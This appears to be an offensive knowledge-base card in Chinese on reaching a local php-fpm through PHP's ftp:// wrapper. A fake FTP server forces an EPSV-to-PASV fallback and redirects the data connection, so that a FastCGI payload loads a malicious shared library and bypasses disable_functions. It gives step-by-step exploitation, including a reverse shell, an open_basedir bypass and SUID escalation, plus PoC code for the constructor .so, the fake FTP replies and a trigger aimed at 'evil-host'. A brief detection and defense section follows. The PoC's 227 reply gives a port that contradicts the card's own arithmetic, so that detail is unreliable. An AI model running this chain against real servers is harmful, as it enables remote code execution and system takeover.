---
id: web-php-rce-ftp-wrapper-pasv-fastcgi-extension-bypass
title: PHP ftp:// 包装器 PASV 降级投递 FastCGI：file_put_contents 把 payload 打进本机 php-fpm，PHP_ADMIN_VALUE 加载恶意 .so 绕 disable_functions
type: scenario
domain: web
path: web/php/rce
technique: php-ftp-wrapper-pasv-fastcgi-extension
tags:
- php
- rce
- disable-functions
- fastcgi
- php-fpm
- ftp
- ssrf
- pasv
- shared-library
- bypass
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-17'
verification:
  verified_by: verifier-V882
  verified_at: '2026-11-17T00:36:06+08:00'
  notes: 已对照9719原文全文核对（工作区 img 为空，原文图片均为 raw.githubusercontent 外链未落盘，无法逐图核对；关键行为均有正文/源码/命令输出佐证）：php_fopen_do_pasv 中 EPSV 结果非229则发PASV、227 数据连接可指向任意 host:port（EPSV 只含端口不可转发）与原文源码片段一致；file_put_contents(ftp://..., payload,0,) 触发 ftp 写、恶意 FTP 应答序列（220/331/230/200/550/000/227/150）与原文脚本一致；PHP_ADMIN_VALUE 'allow_url_include = On\nopen_basedir = /\nextension = /tmp/evil.so'、extension 为全局配置、'Invalid library (maybe not a PHP library)' 后构造函数已执行、SCRIPT_FILENAME 可用 _ 占位不需真实 php 文件、stream_socket_server 本地假 FTP 不出网变体（11451 端口）均与原文一致。dedup：与 web-php-rce-fastcgi-php-admin-value-extension-so 判 likely_duplicate/append_scenario，但既有卡为直连 FPM socket、需已知已存在 php 文件；本卡独有 ftp:// 包装器传输原语（EPSV→PASV 降级、PASV 重定向 FTP-DATA），触发条件与 PoC 不同，--force 保留成立。未验证点：未在本机复现；原文图片外链未核对。非组件版本类未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-ftp-wrapper-pasv-fastcgi-extension-bypass/
draft: false
kb_aliases:
- FTP 伪协议打 php-fpm
- ftp:// 打 FastCGI
- file_put_contents ftp 转发
- EPSV 失败回落 PASV
- FTP-DATA 任意转发
- php-fpm 加载恶意 so
---

## 一句话结论

当目标只有 PHP 代码执行、`disable_functions` 禁用了命令函数、且内网/本机 php-fpm 可达（如 127.0.0.1:9001）时，可先写好含 `__attribute__((constructor))` 的恶意 .so，再用 `file_put_contents('ftp://user:pass@evil/', <FastCGI二进制payload>, 0, $ctx)` 触发 PHP 的 ftp:// 包装器：恶意 FTP 服务器对 `EPSV` 返回非 229 响应迫使 PHP 回落 `PASV`，并在 `227` 应答里把数据连接指向 `127.0.0.1:9001`，PHP 随即将 FCGI 载荷原样发到本机 php-fpm；FPM 按 `PHP_ADMIN_VALUE` 里的 `extension=/tmp/evil.so` 加载恶意扩展，构造函数在 C 层执行命令，绕过 `disable_functions`。

## 原理

- **FTP PASV 的数据连接目标由服务器决定**：被动模式下客户端发 `PASV`，服务器返回 `227 Entering Passive Mode (h1,h2,h3,h4,p1,p2)`，客户端据此连接 `h1.h2.h3.h4:p1*256+p2` 并在该连接上发送/接收文件内容。恶意 FTP 服务器把这段数据连接指向内网/本机任意端口，客户端就会把上传的文件字节原样打到该端口——一条单向的任意 TCP 数据发送原语。
- **EPSV 为何不能转发、如何被绕过**：PHP 的 ftp:// 包装器（`ext/standard/ftp_fopen_wrapper.c` 的 `php_fopen_do_pasv`）优先发送 `EPSV`；EPSV 应答只含 TCP 端口、不含主机，数据连接固定回到控制连接的对端服务器，无法指向第三方。但源码中若 EPSV 返回码不是 229，就会继续发送 `PASV` 并按 227 应答取地址/端口。因此恶意服务器对 EPSV 回一个非 229 状态码（如 `000`），即可强制 PHP 走可控的 PASV 路径。
- **为什么能打 php-fpm**：FastCGI 是二进制协议，而 `file_put_contents` 恰好可以把任意二进制内容作为 FTP 上传数据发送；把数据连接指向 `127.0.0.1:9001`（nginx fastcgi_pass 端口）即等于一个 FastCGI 客户端。payload 中设置 `PHP_ADMIN_VALUE: extension = /tmp/evil.so`（属 `PHP_INI_SYSTEM`，必须用 ADMIN_VALUE；也可加 `open_basedir = /`），FPM 处理请求时会 `dlopen` 该 .so。
- **为什么绕 disable_functions**：`disable_functions` 在 PHP 启动时把函数从函数表删除，运行时改配置无效；但加载扩展发生在 C 层，`__attribute__((constructor))` 在 `dlopen` 时执行 `system()`，不经过被禁的 PHP 函数；即使 .so 不是合法 PHP 扩展、随后报 `Invalid library (maybe not a PHP library)`，构造函数也已经执行。
- **上传 .so 与 open_basedir**：若 open_basedir 限制在 Web 目录，可先用 `mkdir('test');chdir('test');ini_set('open_basedir','..');chdir('..')...;ini_set('open_basedir','/')` 的窄化检查绕过，再用 `file_put_contents('/tmp/evil.so', <二进制>)` 落盘。
- **恶意 FTP 服务器可内置在目标**：目标不出网时，可用 `stream_socket_server` 在目标本地起一个 PHP 假 FTP 服务；FTP 控制连接走本机、PASV 指向本机 FPM 端口即可，全程不出网。

## 触发条件

- 已获得 PHP 代码执行（webshell、文件包含、模板注入、反序列化等），可用函数至少包含 `file_put_contents`（或等价可写 URL 包装器的函数），`allow_url_fopen=On`。
- 命令执行函数被 `disable_functions` 禁用，且无法直接 dl/putenv 等。
- php-fpm 在 TCP 端口（如 127.0.0.1:9001）监听且可从 Web 进程访问；或 Unix socket 场景改用其他 FastCGI 客户端。
- 能写入一个与目标架构兼容的恶意 .so（Web 目录可写或可绕过 open_basedir 写到 /tmp）。
- 能让 PHP 连接一个可控的 FTP 服务：目标可出网到攻击者，或在目标上自建假 FTP 服务（需可用 `stream_socket_server`）。

## 利用步骤

1. 读取 phpinfo/`ini_get` 确认 disable_functions、open_basedir、allow_url_fopen 与 nginx `fastcgi_pass` 端口（读配置或扫本机端口）。
2. 编译恶意 .so（构造函数里 system 反弹 shell/写文件），base64 或十六进制分块上传到目标（可直接用 file_put_contents 或已控 webshell）。
3. 用 FastCGI 客户端脚本构造 FCGI_PARAMS + FCGI_STDIN 二进制 payload，设置 `SCRIPT_FILENAME`（只要加载扩展可填任意已存在路径，甚至用 `_` 占位、不要求 php 文件存在）、`PHP_ADMIN_VALUE: extension = /tmp/evil.so`。
4. 在攻击侧（或目标本地用 stream_socket_server）起假 FTP 服务：对 EPSV 返回非 229，对 PASV 返回 `227 Entering Passive Mode (127,0,0,1,<p1>,<p2>)`，p1/p2 指向 php-fpm 端口（9001 = 35*256+41）。
5. 用 `file_put_contents('ftp://user:pass@evil:9999/x', $payload, 0, stream_context_create(['ftp'=>['overwrite'=>true]]))` 发送 payload；FPM 加载 .so，命令执行。
6. 访问任意 PHP 页面（或再次触发 FPM 请求）即可再次执行扩展构造函数；命令结果写到 /tmp 后读取，或直接反弹 shell。
7. 后续：读 flag、SUID 提权等（案例通过 SUID php 读 root 700 的 /flag）。

## PoC

恶意 .so：

```c
#define _GNU_SOURCE
#include <stdlib.h>
__attribute__ ((__constructor__)) void preload (void) {
    system("touch /var/www/html/pwned");
}
// gcc evil.c -o evil.so --shared -fPIC
```

假 FTP 服务（关键应答，PHP 侧 EPSV 必须收到非 229）：

```python
conn.send(b'220 (vsFTPd 3.0.3)\r\n')
conn.recv(0xff); conn.send(b'331 Please specify the password.\r\n')
conn.recv(0xff); conn.send(b'230 Login successful.\r\n')
conn.recv(0xff); conn.send(b'200 Switching to Binary mode.\r\n')
conn.recv(0xff); conn.send(b'550 Could not get file size.\r\n')
conn.recv(0xff); conn.send(b'000 use PASV then\r\n')          # EPSV -> 非 229
conn.recv(0xff); conn.send(b'227 Entering Passive Mode (127,0,0,1,0,9001).\r\n')
conn.recv(0xff); conn.send(b'150 Ok to send data.\r\n')       # 之后发送 FCGI payload
```

FastCGI payload 核心（phith0n fpm.py 改）：

```python
'PHP_ADMIN_VALUE': 'allow_url_include = On\nopen_basedir = /\nextension = /tmp/evil.so'
```

PHP 触发：

```php
$ctx = stream_context_create(array('ftp' => array('overwrite' => true)));
file_put_contents('ftp://aa:passwd@evil-host:9999/x', $fcgi_payload, 0, $ctx);
```

## 变体与关联

- 变体：目标不出网时，把假 FTP 服务器用 PHP `stream_socket_server` 跑在目标本地，控制连接与数据连接都走本机，payload 直接指向 127.0.0.1:11451 等 FPM 端口。
- 变体：PHP ftp:// 的数据连接只承载单向写；若需读取内网响应，可结合 RETR 方向或改用 gopher。
- 关联：直连 FPM 的扩展加载见 [[web-php-rce-fastcgi-php-admin-value-extension-so]]；gopher SSRF 版 FastCGI 见 [[web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend]]；通用 FTP PASV 重定向 SSRF 见 [[web-generic-ssrf-ftp-client-pasv-redirect-localhost-shell]]；open_basedir chdir 绕过见 [[web-php-open-basedir-bypass-classic-methods]]。
- 边界：目标只监听 Unix socket 且 PHP 无法用 socket 时需换 FastCGI 客户端；`allow_url_fopen=Off`、ftp 包装器被禁用、FPM 禁改 `extension`/强制 `php_admin_value[extension]` 或出站/本机连接被拦截时失效；FTP 控制连接要求目标能连到恶意服务或其本地副本。

## 检测与防御

- 检测：FPM 日志出现 `PHP_ADMIN_VALUE`、`extension =`、`Invalid library (maybe not a PHP library)`；Web 进程发起 FTP 控制连接后紧跟指向本机 FPM 端口的数据连接；Web 目录或 /tmp 出现新增 .so；`file_put_contents` 调用带 `ftp://` 且 PASV 应答 IP 与 FTP 服务端不一致。
- 防御：`allow_url_fopen=Off`、禁用 ftp/gopher 等包装器（stream_wrapper_unregister）；FPM 只监听 Unix socket 并限制权限，pool 中固定 `php_admin_value[extension]` 为空；`open_basedir` + `disable_functions` 联合（禁用 file_put_contents、stream_socket_server 等写原语）；AppArmor/SELinux 禁止 Web 进程 dlopen 任意路径；监控本机 FPM 端口的非 Web 服务器来源连接。
